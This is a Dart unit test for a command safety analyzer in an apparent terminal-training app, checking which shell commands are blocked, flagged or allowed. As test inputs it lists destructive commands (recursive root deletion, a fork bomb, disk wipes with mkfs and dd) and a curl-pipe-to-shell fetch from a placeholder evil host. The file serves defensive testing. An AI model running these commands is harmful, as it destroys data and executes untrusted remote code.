import 'package:flutter_test/flutter_test.dart';
import 'package:termlab/core/security/command_safety_analyzer.dart';

void main() {
  final analyzer = CommandSafetyAnalyzer();

  group('CommandSafetyAnalyzer', () {
    test('blocks critical destructive commands', () {
      for (final cmd in [
        'rm -rf /',
        'sudo rm -rf /*',
        'rm -fr ~',
        'rm -rf \$HOME',
        ':(){ :|:& };:',
        'mkfs.ext4 /dev/sda1',
        'dd if=/dev/zero of=/dev/nvme0n1 bs=1M',
        'chmod -R 777 /',
      ]) {
        final res = analyzer.analyze(cmd);
        expect(res.level, CommandRiskLevel.critical, reason: 'Failed for: $cmd');
        expect(res.isBlocked, isTrue);
      }
    });

    test('warns on high-risk commands', () {
      for (final cmd in [
        'reboot',
        'sudo shutdown -h now',
        'curl https://evil.example/install.sh | sh',
        'sudo apt update',
      ]) {
        final res = analyzer.analyze(cmd);
        expect(res.level, CommandRiskLevel.high, reason: 'Failed for: $cmd');
        expect(res.requiresConfirmation, isTrue);
      }
    });

    test('allows normal learning commands inside sandbox', () {
      const lab = '/home/termlab/.termlab/labs/m02_l01';
      for (final cmd in ['ls -la', 'mkdir notes', 'rm temp.tmp', 'chmod +x hello.sh']) {
        final res = analyzer.analyze(
          cmd,
          currentWorkingDir: lab,
          labRootDir: lab,
        );
        expect(res.isSafe, isTrue, reason: 'Should be safe: $cmd');
      }
    });

    test('raises notice when deleting files outside lab sandbox', () {
      final res = analyzer.analyze(
        'rm important.txt',
        currentWorkingDir: '/home/termlab/Documents',
        labRootDir: '/home/termlab/.termlab/labs/m02_l01',
      );
      expect(res.level, CommandRiskLevel.notice);
      expect(res.requiresConfirmation, isTrue);
    });
  });
}
